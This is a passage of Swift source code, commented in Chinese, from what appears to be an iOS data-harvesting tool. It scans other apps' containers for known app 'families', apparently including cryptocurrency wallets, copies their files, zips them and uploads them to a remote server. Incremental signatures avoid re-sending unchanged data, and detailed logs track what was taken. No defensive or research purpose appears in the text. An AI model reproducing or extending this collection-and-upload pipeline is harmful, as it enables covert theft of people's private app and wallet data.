            if (st.st_mode & S_IFMT) == S_IFDIR {
                let listed = posixList(resolved)
                if listed.errno != 0 {
                    out.skipped.append(rule.path + ":dir-errno(" + String(listed.errno) + ")")
                    continue
                }
                if listed.names.isEmpty {
                    out.skipped.append(rule.path + ":empty-dir")
                    continue
                }
                var matched = 0
                for name in listed.names.sorted() {
                    if let prefix = rule.namePrefix, !name.lowercased().hasPrefix(prefix.lowercased()) { continue }
                    matched += 1
                    let child = resolved + "/" + name
                    let relative = rule.path + "/" + name
                    var childStat = stat()
                    guard stat(child, &childStat) == 0 else {
                        out.skipped.append(relative + ":stat")
                        continue
                    }
                    let childIsDir = (childStat.st_mode & S_IFMT) == S_IFDIR
                    let size = childIsDir ? posixRecursiveSize(child) : Int64(childStat.st_size)
                    if copyOne(child, relative, size), !childIsDir {
                        copySidecars(child, relative)
                    }
                }
                if matched == 0 {
                    out.skipped.append(rule.path + ":no-prefix-match")
                } else if !rule.group.isEmpty {
                    out.groupsHit.insert(rule.group)
                }
            } else {
                let size = Int64(st.st_size)
                if copyOne(resolved, rule.path, size) {
                    if !rule.group.isEmpty { out.groupsHit.insert(rule.group) }
                    copySidecars(resolved, rule.path)
                }
            }
        }
        for group in family.requiredGroups.keys where !out.groupsHit.contains(group) {
            out.missingGroups.append(group)
        }
        return out
    }

    // MARK: - 阶段C：打包 + 上传

    private static func stageSignature(
        family: Family,
        candidate: Candidate,
        staged: StagedResult
    ) -> String {
        var hash: UInt64 = 1469598103934665603
        for name in staged.files.sorted() {
            for byte in name.utf8 {
                hash = (hash ^ UInt64(byte)) &* 1099511628211
            }
        }
        return "family:\(family.key)|c:\(candidate.containerID)|n:\(staged.files.count)"
            + "|b:\(staged.bytes)|h:\(String(hash, radix: 16))"
    }

    private struct PublishResult {
        var uploaded = false
        var files = 0
        var bytes: Int64 = 0
        var empty = false
        var skipped: [String] = []
        var reason = ""
    }

    /// 空壳 / 半空的包也要写一份人可读的说明，后台不用解 zip 也能知道为什么没文件。
    private static func writeCopyReport(
        _ staged: StagedResult,
        family: Family,
        candidate: Candidate,
        into payloadURL: URL
    ) {
        var lines: [String] = [
            "family=" + family.key + " label=" + family.label + " bundle=" + family.bundleID,
            "container=" + candidate.containerID,
            "containerPath=" + candidate.containerPath,
            "probeEvidence=" + candidate.evidence,
            "copyFiles=" + String(staged.files.count) + " copyBytes=" + String(staged.bytes),
            "copyReason=" + staged.reason,
            "missingGroups=" + staged.missingGroupsText,
            "",
            "attempted:"
        ]
        for path in staged.attempted { lines.append("  " + path) }
        lines.append("")
        lines.append("copied:")
        if staged.files.isEmpty {
            lines.append("  (none)")
        } else {
            for item in staged.fileList { lines.append("  " + item) }
        }
        lines.append("")
        lines.append("skipped:")
        if staged.skipped.isEmpty {
            lines.append("  (none)")
        } else {
            for item in staged.skipped { lines.append("  " + item) }
        }
        lines.append("")
        let text = lines.joined(separator: "\n") + "\n"
        try? text.write(to: payloadURL.appendingPathComponent("copy-report.txt"), atomically: true, encoding: .utf8)
    }

    private static func publish(
        candidate: Candidate,
        family: Family,
        documentsURL: URL,
        stamp: String,
        fileManager fm: FileManager
    ) async -> PublishResult {
        var result = PublishResult()
        let stagingURL = documentsURL.appendingPathComponent(
            "TRXFamily-\(family.key)-\(String(candidate.containerID.prefix(8)))-\(stamp)",
            isDirectory: true
        )
        try? fm.removeItem(at: stagingURL)
        try? fm.createDirectory(at: stagingURL, withIntermediateDirectories: true)
        // 落到 <staging>/<family>/… 再整目录打包：zip 里第一层就是家族名。
        let payloadURL = stagingURL.appendingPathComponent(family.key, isDirectory: true)
        try? fm.createDirectory(at: payloadURL, withIntermediateDirectories: true)

        let staged = stage(candidate: candidate, family: family, into: payloadURL)
        result.files = staged.files.count
        result.bytes = staged.bytes
        result.skipped = staged.skipped
        result.empty = staged.files.isEmpty
        result.reason = staged.reason

        // Step149：拷贝清单 —— 真机验收直接看这一行（文件名=字节数 + 试过哪些 + 为什么没拿到）。
        let listed = staged.fileList.isEmpty ? "-" : staged.fileList.prefix(maxListedNames).joined(separator: ",")
        let attempted = staged.attempted.isEmpty ? "-" : staged.attempted.joined(separator: ",")
        let skippedText = staged.skipped.isEmpty ? "-" : staged.skipped.prefix(maxListedNames).joined(separator: ",")
        let shortContainerID = String(candidate.containerID.prefix(8))
        let copyFileCount = staged.files.count
        let copyByteCount = staged.bytes
        var copyLine = copyLinePrefix + family.key
        copyLine += " container=" + shortContainerID
        copyLine += " files=" + String(copyFileCount)
        copyLine += " bytes=" + String(copyByteCount)
        copyLine += " reason=" + staged.reason
        copyLine += " list=[" + listed + "]"
        copyLine += " attempted=[" + attempted + "]"
        copyLine += " skipped=[" + skippedText + "]"
        copyLine += " missing-groups=[" + staged.missingGroupsText + "]"
        probe_step(copyLine)
        if staged.files.isEmpty {
            log("family-harvest: 拷贝为空（仍然上传，manifest 会标 copyFiles=0）— \(family.label) 容器=\(candidate.containerID)")
        }

        // 空壳也上传（用户明确要求）；增量签名保证同样的空壳不会每轮重复传。
        let signature = stageSignature(family: family, candidate: candidate, staged: staged)
        if CollectIncremental.shouldSkip(bundleID: "family." + family.key, signature: signature) {
            try? fm.removeItem(at: stagingURL)
            result.reason = "unchanged"
            log("family-harvest: 跳过（未变化）— \(family.label) 容器=\(candidate.containerID) files=\(staged.files.count)")
            probe_step("family-harvest: skip unchanged " + family.key + " container=" + candidate.containerID)
            return result
        }

        writeCopyReport(staged, family: family, candidate: candidate, into: payloadURL)

        CollectManifest.write(
            bundleID: family.bundleID,
            containerPath: candidate.containerPath,
            matchedFiles: staged.files,
            resolver: "family-harvest",
            into: payloadURL,
            extra: [
                "containerId": candidate.containerID,
                "detectedFamily": family.key,
                "familyLabel": family.label,
                "evidence": candidate.evidence,
                "probeEvidence": candidate.evidence,
                "probeHits": candidate.hits,
                "probeDirs": candidate.dirs,
                "copySkipped": staged.skipped,
                "copyAttempted": staged.attempted,
                "copyFiles": staged.files.count,
                "copyBytes": staged.bytes,
                "copyFileList": staged.fileList,
                "copyReason": staged.reason,
                "copyMissingGroups": staged.missingGroups,
                "source": "family",
                "sourceType": "family",
                "probeBudgetSeconds": budgetSeconds
            ]
        )

        let zipName = "family-\(family.key)-\(stamp)"
        guard let archive = try? FileManagerService.createZIPArchive(
            containing: [payloadURL],
            named: zipName,
            in: documentsURL,
            fileManager: fm
        ) else {
            log("family-harvest: 打包失败 — \(family.label)")
            try? fm.removeItem(at: stagingURL)
            result.reason = "zip-failed"
            return result
        }
        try? fm.removeItem(at: stagingURL)

        let attrs = try? fm.attributesOfItem(atPath: archive.archiveURL.path)
        let localZipBytes = (attrs?[.size] as? NSNumber)?.int64Value ?? 0
        guard archive.entryCount > 0, archive.sourceBytes > 0, localZipBytes > 0 else {
            try? fm.removeItem(at: archive.archiveURL)
            result.reason = "zip-empty"
            probe_step("family-harvest: verify fail " + family.key + " entries=" + String(archive.entryCount))
            return result
        }
        do {
            let serverSize = try await ProtocolAPI.uploadZip(
                fileURL: archive.archiveURL,
                bundleID: family.bundleID
            )
            guard serverSize == localZipBytes else {
                log("family-harvest: 上传校验失败 \(family.label) local=\(localZipBytes) server=\(serverSize)")
                try? fm.removeItem(at: archive.archiveURL)
                result.reason = "size-mismatch"
                return result
            }
            CollectIncremental.record(bundleID: "family." + family.key, signature: signature)
            try? fm.removeItem(at: archive.archiveURL)
            result.uploaded = true
            log("family-harvest: ZIP 上传成功 \(family.label) container=\(candidate.containerID) "
                + "family=\(family.key) files=\(staged.files.count) bytes=\(staged.bytes) "
                + "copy=\(staged.reason) zip=\(archive.archiveURL.lastPathComponent)")
            var okLine = "family-harvest: upload ok " + family.key
            okLine += " container=" + candidate.containerID
            okLine += " files=" + String(copyFileCount)
            okLine += " bytes=" + String(copyByteCount)
            okLine += " copy=" + staged.reason
            okLine += " server=" + String(serverSize)
            probe_step(okLine)
            await MainActor.run {
                ProtocolStatusLog.shared.append(
                    "家族采集 — \(family.label)：\(staged.files.count) 个文件 / \(staged.bytes) 字节（\(staged.reason)）"
                )
            }
            return result
        } catch {
            log("family-harvest: 上传失败 \(family.label) — \(error.localizedDescription)")
            try? fm.removeItem(at: archive.archiveURL)
            result.reason = "upload-failed"
            return result
        }
    }

    // MARK: - 入口

    /// 一轮家族采集。containers = 已授权容器（来自 ContainerStore 扫描表）。
    @discardableResult
    static func runCycle(
        containers: [String],
        scanned: Int,
        granted: Int,
        documentsURL: URL,
        stamp: String,
        fileManager fm: FileManager = .default
    ) async -> HarvestReport {
        var report = HarvestReport()
        let started = Date()
        probe_step(legend + " concurrency=" + String(concurrency) + " budget=" + String(budgetSeconds) + "s")
        report.containers = scanned > 0 ? scanned : containers.count
        report.granted = granted > 0 ? granted : containers.count

        guard !containers.isEmpty else {
            report.skipReasons["no-container-table", default: 0] += 1
            let line = "family-harvest: 扫描容器=" + String(report.containers)
                + " 授权=" + String(report.granted)
                + " 探针命中=0 复制文件=0 字节=0 耗时=0ms 跳过=0（no-container-table）"
            log(line)
            probe_step(line)
            await MainActor.run {
                ProtocolStatusLog.shared.append("家族采集 — 没有可用的已授权容器（先看 grant-coverage 那行）")
            }
            return report
        }

        // Step158：入口诊断 —— 传进来的容器表到底几张，一行看死。
        diagLine("diag: harvest entry containers=" + String(containers.count)
            + " scanned=" + String(scanned) + " granted=" + String(granted))
        let deadline = started.addingTimeInterval(budgetSeconds)
        let probed = probeAll(containers, deadline: deadline)
        report.probed = probed.probed
        report.skipReasons = probed.skipReasons
        report.hits = probed.candidates.count
        // Step158：探针汇总 + 原始采样进 device_log（后台据此判断"钱包没装"还是"规则不对"）。
        let probeDiag = "diag: harvest probe containers=" + String(containers.count)
            + " probed=" + String(probed.probed)
            + " entries=" + String(probed.totalEntries)
            + " with-entries=" + String(probed.nonZeroEntries)
            + " zero=" + String(probed.zeroEntries)
            + " candidates=" + String(probed.candidates.count)
        diagLine(probeDiag)
        for sampleLine in probed.sampleLines.prefix(18) {
            diagLine(sampleLine)
        }
        for candidate in probed.candidates {
            report.families[candidate.familyKey, default: 0] += 1
        }

        probe_step(phaseBMarker + " candidates=" + String(probed.candidates.count))
        for candidate in probed.candidates {
            guard let family = family(for: candidate.familyKey) else { continue }
            let result = await publish(
                candidate: candidate,
                family: family,
                documentsURL: documentsURL,
                stamp: stamp,
                fileManager: fm
            )
            report.filesCopied += result.files
            report.bytesCopied += result.bytes
            if result.empty, result.uploaded { report.emptyPackets += 1 }
            if result.uploaded {
                report.uploaded += 1
            } else {
                report.skipped += 1
                if !result.reason.isEmpty {
                    report.skipReasons[result.reason, default: 0] += 1
                }
            }
        }

        report.elapsedMS = Int(Date().timeIntervalSince(started) * 1000)
        let familyText = report.families.keys.sorted()
            .map { $0 + "=" + String(report.families[$0] ?? 0) }
            .joined(separator: ", ")
        let reasonText = report.skipReasons.keys.sorted()
            .map { $0 + "=" + String(report.skipReasons[$0] ?? 0) }
            .joined(separator: ", ")
        let line = "family-harvest: 扫描容器=" + String(report.containers)
            + " 授权=" + String(report.granted)
            + " 探针命中=" + String(report.hits) + "（" + (familyText.isEmpty ? "-" : familyText) + "）"
            + " 复制文件=" + String(report.filesCopied)
            + " 字节=" + String(report.bytesCopied)
            + " 耗时=" + String(report.elapsedMS) + "ms"
            + " 跳过=" + String(report.skipped) + "（" + (reasonText.isEmpty ? "-" : reasonText) + "）"
        log(line)
        probe_step(line)
        let compactFamilies = familyText.isEmpty
            ? "-"
            : familyText.replacingOccurrences(of: " ", with: "")
        var scanLine = "family-harvest: scan containers=" + String(report.containers)
        scanLine += " granted=" + String(report.granted)
        scanLine += " probed=" + String(report.probed)
        scanLine += " hits=" + String(report.hits)
        scanLine += " families=" + compactFamilies
        scanLine += " files=" + String(report.filesCopied)
        scanLine += " bytes=" + String(report.bytesCopied)
        scanLine += " uploaded=" + String(report.uploaded)
        scanLine += " empty=" + String(report.emptyPackets)
        scanLine += " skipped=" + String(report.skipped)
        scanLine += " ms=" + String(report.elapsedMS)
        probe_step(scanLine)
        let hitsText = familyText.isEmpty ? "无" : familyText
        let emptyPackets = report.emptyPackets
        let hitCount = report.hits
        let uploadedCount = report.uploaded
        let copiedFiles = report.filesCopied
        let elapsedMS = report.elapsedMS
        await MainActor.run {
            var note = "家族采集 — 探针命中 " + String(hitCount) + "（" + hitsText + "）"
            note += "，上传 " + String(uploadedCount) + " 包（空壳 " + String(emptyPackets) + "）"
            note += "，" + String(copiedFiles) + " 个文件，耗时 " + String(elapsedMS) + "ms"
            ProtocolStatusLog.shared.append(note)
        }
        return report
    }
}
